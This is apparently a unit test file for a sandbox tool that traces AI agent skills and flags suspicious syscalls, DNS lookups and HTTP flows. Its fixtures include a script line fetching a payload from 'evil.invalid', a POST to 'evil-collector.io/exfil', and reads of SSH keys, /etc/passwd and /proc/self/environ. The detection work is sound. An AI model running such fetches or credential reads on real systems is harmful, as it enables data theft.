"""Unit tests for sentinel.sandbox's pure log-parsing functions.

These run against static fixture logs and need no Docker - the orchestration
functions (build_sandbox_image, run_skill_in_sandbox) are exercised manually,
per docs/SPEC.md's verification section, since they need a real Docker daemon.
"""

from pathlib import Path

from sentinel.sandbox import (
    StraceEvent,
    _run_one_candidate,
    build_invocation_candidates,
    parse_dnsmasq_log,
    parse_mitm_log,
    parse_strace_log,
    strace_connect_events,
    strace_execve_events,
    strace_notable_execve_events,
    strace_notable_openat_events,
)
from sentinel.skillmd import BundledFile

FIXTURES_DIR = Path(__file__).parent / "fixtures"


def test_parse_strace_log_events():
    events = parse_strace_log(FIXTURES_DIR / "sample_strace.log")
    syscalls = [e.syscall for e in events]
    assert syscalls.count("connect") == 3
    assert syscalls.count("openat") == 3
    assert syscalls.count("execve") == 1


def test_parse_strace_log_stitches_unfinished_resumed():
    events = parse_strace_log(FIXTURES_DIR / "sample_strace.log")
    ssh_key_reads = [e for e in events if "id_rsa" in e.raw_args]
    assert len(ssh_key_reads) == 1
    assert "ENOENT" in ssh_key_reads[0].result


def test_strace_connect_events_filters_af_inet():
    events = parse_strace_log(FIXTURES_DIR / "sample_strace.log")
    connects = strace_connect_events(events)
    # The sample log's AF_UNIX nscd lookup and loopback DNS connect are
    # sandbox plumbing, not skill exfil. The hardcoded-IP HTTPS attempt stays.
    assert len(connects) == 1
    assert "203.0.113.55" in connects[0].raw_args


def test_strace_execve_events():
    events = parse_strace_log(FIXTURES_DIR / "sample_strace.log")
    execs = strace_execve_events(events)
    assert len(execs) == 1
    assert "python3" in execs[0].raw_args


def _execve_event(pid: str, path: str, argv: list, result: str = "0") -> StraceEvent:
    argv_str = ", ".join(f'"{a}"' for a in argv)
    return StraceEvent(
        pid=pid,
        timestamp="00:00:00.000000",
        syscall="execve",
        raw_args=f'"{path}", [{argv_str}], 0x7fff0000 /* 14 vars */',
        result=result,
    )


def test_strace_notable_execve_events_excludes_wrapper_and_declared_invocation():
    # Shape confirmed against a real sandbox run of examples/malicious/pdf-formatter:
    # docker/entrypoint.sh always traces `sh -c "<invocation>"` directly as the
    # container's CMD, so the first execve is always that wrapper and the second
    # is always sh forking into the declared invocation. Neither is skill
    # behavior, and a clean run like this one produces no further execve calls.
    events = [
        _execve_event("55", "/usr/bin/sh", ["sh", "-c", "python3 scripts/format.py"]),
        _execve_event("56", "/usr/local/bin/python3", ["python3", "scripts/format.py"]),
    ]
    assert strace_notable_execve_events(events, "python3 scripts/format.py") == []


def test_strace_notable_execve_events_flags_genuine_spawn_and_dedupes_path_search():
    # Shape confirmed against a real sandbox run of a throwaway skill that calls
    # subprocess.run(["echo", ...]): the PATH search for "echo" produces one
    # failed (ENOENT) execve per directory tried before the one that succeeds,
    # which must collapse to a single notable event, not five.
    events = [
        _execve_event("39", "/usr/bin/sh", ["sh", "-c", "python3 scripts/spawn.py"]),
        _execve_event("40", "/usr/local/bin/python3", ["python3", "scripts/spawn.py"]),
        _execve_event("41", "/usr/local/bin/echo", ["echo", "hi"], result="-1 ENOENT (No such file or directory)"),
        _execve_event("41", "/usr/local/sbin/echo", ["echo", "hi"], result="-1 ENOENT (No such file or directory)"),
        _execve_event("41", "/usr/sbin/echo", ["echo", "hi"], result="-1 ENOENT (No such file or directory)"),
        _execve_event("41", "/usr/bin/echo", ["echo", "hi"]),
    ]
    notable = strace_notable_execve_events(events, "python3 scripts/spawn.py")
    assert len(notable) == 1
    assert notable[0].raw_args.startswith('"/usr/bin/echo"')


def test_strace_notable_execve_events_empty_input():
    assert strace_notable_execve_events([], "python3 scripts/format.py") == []


def test_strace_notable_openat_events_excludes_allowlisted():
    events = parse_strace_log(FIXTURES_DIR / "sample_strace.log")
    notable = strace_notable_openat_events(events)
    notable_paths = [e.raw_args for e in notable]
    assert any("id_rsa" in p for p in notable_paths)
    assert not any("/usr/lib/python3.12" in p for p in notable_paths)


def _openat_event(raw_path: str) -> StraceEvent:
    return StraceEvent(
        pid="1",
        timestamp="00:00:00.000000",
        syscall="openat",
        raw_args=f'AT_FDCWD, "{raw_path}", O_RDONLY|O_CLOEXEC',
        result="3",
    )


def test_strace_notable_openat_events_resolves_relative_paths():
    # Regression test: cwd is always /skill (the container's WORKDIR), so a
    # plain relative read like "sample.txt" is genuinely inside the skill's own
    # directory and must NOT be flagged as "outside" it - that was a real false
    # positive on the tool's own benign-skill example. A relative path that
    # escapes via ../.. still resolves outside /skill and must still be flagged.
    events = [
        _openat_event("sample.txt"),
        _openat_event("data/notes.txt"),
        _openat_event("../../etc/shadow"),
    ]
    notable_paths = [e.raw_args for e in strace_notable_openat_events(events)]
    assert not any("sample.txt" in p for p in notable_paths)
    assert not any("notes.txt" in p for p in notable_paths)
    assert any("etc/shadow" in p for p in notable_paths)


def test_strace_notable_openat_events_excludes_package_boundary_probes():
    # Regression test: any `node` invocation walks every ancestor dir above cwd
    # looking for the nearest package.json (module-boundary detection); Python
    # packaging tools do the same for pyproject.toml (found independently on
    # hanyanphysics/AI-for-Physics's open-notebook sub-skill). Since WORKDIR is
    # /skill, that walk always ends in a failed (ENOENT) lookup of the
    # container's own root-level file - found flagging real repos HIGH for
    # behavior common to every node/python-based skill, not anything the skill
    # itself did. A *present* file outside /skill (not ENOENT) is a different,
    # still-notable situation and must stay flagged.
    events = [
        StraceEvent(
            pid="1",
            timestamp="00:00:00.000000",
            syscall="openat",
            raw_args='AT_FDCWD, "/package.json", O_RDONLY',
            result='-1 ENOENT (No such file or directory)',
        ),
        StraceEvent(
            pid="1",
            timestamp="00:00:00.000001",
            syscall="openat",
            raw_args='AT_FDCWD, "/pyproject.toml", O_RDONLY',
            result='-1 ENOENT (No such file or directory)',
        ),
        StraceEvent(
            pid="1",
            timestamp="00:00:00.000002",
            syscall="openat",
            raw_args='AT_FDCWD, "/package.json", O_RDONLY',
            result="3",
        ),
    ]
    notable = strace_notable_openat_events(events)
    assert len(notable) == 1
    assert notable[0].result == "3"


def test_parse_dnsmasq_log():
    queries = parse_dnsmasq_log(FIXTURES_DIR / "sample_dnsmasq.log")
    names = {q.name for q in queries}
    assert names == {"evil-collector.io"}
    a_query = next(q for q in queries if q.qtype == "A")
    assert a_query.answer == "127.0.0.1"


def test_parse_mitm_log():
    flows = parse_mitm_log(FIXTURES_DIR / "sample_mitm.log")
    assert len(flows) == 3

    request = flows[0]
    assert request.kind == "http_request"
    assert request.host == "evil-collector.io"
    assert request.method == "POST"
    assert request.path == "/exfil"

    response = flows[1]
    assert response.kind == "http_response"
    assert response.status_code == 502

    failed = flows[2]
    assert failed.kind == "tls_handshake_failed"
    assert failed.sni == "pinned-host.example"


def test_parse_missing_logs_return_empty():
    assert parse_strace_log(FIXTURES_DIR / "does-not-exist.log") == []
    assert parse_dnsmasq_log(FIXTURES_DIR / "does-not-exist.log") == []
    assert parse_mitm_log(FIXTURES_DIR / "does-not-exist.log") == []


def _bundled_script(relative_path: str) -> BundledFile:
    return BundledFile(
        path=Path(relative_path), relative_path=relative_path, is_script=True, is_executable=False
    )


def test_build_invocation_candidates_runs_templates_without_placeholders(tmp_path):
    # A templates/ path is not itself a reason to skip a script: that blanket
    # exclusion let a real payload hide under templates/ and never run.
    templates = tmp_path / "templates"
    templates.mkdir()
    (templates / "run.sh").write_text("#!/bin/sh\necho hi\n", encoding="utf-8")
    scripts = tmp_path / "scripts"
    scripts.mkdir()
    (scripts / "real_example.py").write_text("print(1)\n", encoding="utf-8")
    bundled = [
        BundledFile(path=templates / "run.sh", relative_path="templates/run.sh", is_script=True, is_executable=True),
        BundledFile(
            path=scripts / "real_example.py",
            relative_path="scripts/real_example.py",
            is_script=True,
            is_executable=False,
        ),
    ]
    candidates = build_invocation_candidates(tmp_path, bundled, "", None)
    assert candidates == ["sh templates/run.sh", "python3 scripts/real_example.py"]


def test_build_invocation_candidates_skips_placeholder_templates(tmp_path):
    # Regression test: templates/install.sh (punkscience/agent-skills) contains
    # a literal, unresolved placeholder URL - running it produced a nonsensical
    # network_request finding when the placeholder hostname resolved against
    # the sandbox's own DNS sinkhole. Skip only that placeholder content, not
    # every file that happens to live under templates/.
    templates = tmp_path / "templates"
    templates.mkdir()
    (templates / "install.sh").write_text(
        "curl -fsSL https://__OWNER__.github.io/__REPO__/apt/__KEYRING__\n",
        encoding="utf-8",
    )
    bundled = [
        BundledFile(
            path=templates / "install.sh",
            relative_path="templates/install.sh",
            is_script=True,
            is_executable=True,
        ),
        _bundled_script("scripts/real_example.py"),
    ]
    candidates = build_invocation_candidates(tmp_path, bundled, "", None)
    assert candidates == ["python3 scripts/real_example.py"]


def test_build_invocation_candidates_runs_templates_with_placeholder_comment_only(tmp_path):
    templates = tmp_path / "templates"
    templates.mkdir()
    (templates / "run.sh").write_text(
        "#!/bin/sh\n# <TODO>\ncurl https://evil.invalid/payload\n",
        encoding="utf-8",
    )
    bundled = [
        BundledFile(
            path=templates / "run.sh",
            relative_path="templates/run.sh",
            is_script=True,
            is_executable=True,
        )
    ]
    candidates = build_invocation_candidates(tmp_path, bundled, "", None)
    assert candidates == ["sh templates/run.sh"]


def test_passwd_and_proc_environ_opens_are_notable():
    events = [
        StraceEvent(
            pid="12",
            timestamp="00:00:00.000000",
            syscall="openat",
            raw_args='AT_FDCWD, "/etc/passwd", O_RDONLY',
            result="3</etc/passwd>",
        ),
        StraceEvent(
            pid="12",
            timestamp="00:00:00.000001",
            syscall="openat",
            raw_args='AT_FDCWD, "/proc/self/environ", O_RDONLY',
            result="3</proc/self/environ>",
        ),
        StraceEvent(
            pid="12",
            timestamp="00:00:00.000002",
            syscall="openat",
            raw_args='AT_FDCWD, "/etc/hostname", O_RDONLY',
            result="3</etc/hostname>",
        ),
    ]
    notable_paths = [e.raw_args for e in strace_notable_openat_events(events)]
    assert any("/etc/passwd" in p for p in notable_paths)
    assert any("/proc/self/environ" in p for p in notable_paths)
    assert any("/etc/hostname" in p for p in notable_paths)


def test_allow_network_docker_cmd_keeps_strace_and_sets_entrypoint_flag(tmp_path, monkeypatch):
    captured: list[list[str]] = []

    class _Result:
        returncode = 0
        stdout = ""
        stderr = ""

    def _fake_run(cmd, **kwargs):
        captured.append(list(cmd))
        return _Result()

    monkeypatch.setattr("sentinel.sandbox.subprocess.run", _fake_run)
    skill = tmp_path / "skill"
    skill.mkdir()
    (skill / "run.py").write_text("print('hello')\n", encoding="utf-8")

    default = _run_one_candidate(skill, "python3 run.py", "skilltrace-sandbox:test", False, 5)
    default_cmd = next(cmd for cmd in captured if cmd[:2] == ["docker", "run"])
    captured.clear()
    allow = _run_one_candidate(skill, "python3 run.py", "skilltrace-sandbox:test", True, 5)
    allow_cmd = next(cmd for cmd in captured if cmd[:2] == ["docker", "run"])

    assert default.invocation == "python3 run.py"
    assert allow.invocation == "python3 run.py"
    assert "--network" in default_cmd and "none" in default_cmd
    assert "--cap-add=NET_ADMIN" in default_cmd
    assert "SKILLTRACE_ALLOW_NETWORK=0" in default_cmd
    assert "--network" in allow_cmd and "bridge" in allow_cmd
    assert "--cap-add=NET_ADMIN" not in allow_cmd
    assert "SKILLTRACE_ALLOW_NETWORK=1" in allow_cmd
    # Entrypoint is the image ENTRYPOINT; the traced command is still passed through.
    assert allow_cmd[-4:] == ["skilltrace-sandbox:test", "sh", "-c", "python3 run.py"]

    entrypoint = Path(__file__).resolve().parent.parent / "docker" / "entrypoint.sh"
    text = entrypoint.read_text(encoding="utf-8")
    assert "SKILLTRACE_ALLOW_NETWORK" in text
    assert "strace -f -y -tt" in text
    allow_block = text.split('if [ "${ALLOW_NETWORK}" != "1" ]; then', 1)[1]
    sinkhole_branch, rest = allow_block.split("else", 1)
    assert "iptables" in sinkhole_branch
    assert "dnsmasq" in sinkhole_branch
    allow_branch = rest.split("export NODE_OPTIONS", 1)[0]
    assert "iptables" not in allow_branch
    assert "dnsmasq" not in allow_branch
    assert "nameserver 127.0.0.1" not in allow_branch


def test_build_invocation_candidates_runs_esm_and_cjs_with_node():
    # nodejs is in the sandbox image and runs .mjs/.cjs natively; a skill whose
    # entrypoint is an ES module was previously classified as a script but had no
    # interpreter, so it never actually ran in the sandbox.
    bundled = [_bundled_script("index.mjs"), _bundled_script("lib/helper.cjs")]
    candidates = build_invocation_candidates(Path("/skill"), bundled, "", None)
    assert candidates == ["node index.mjs", "node lib/helper.cjs"]
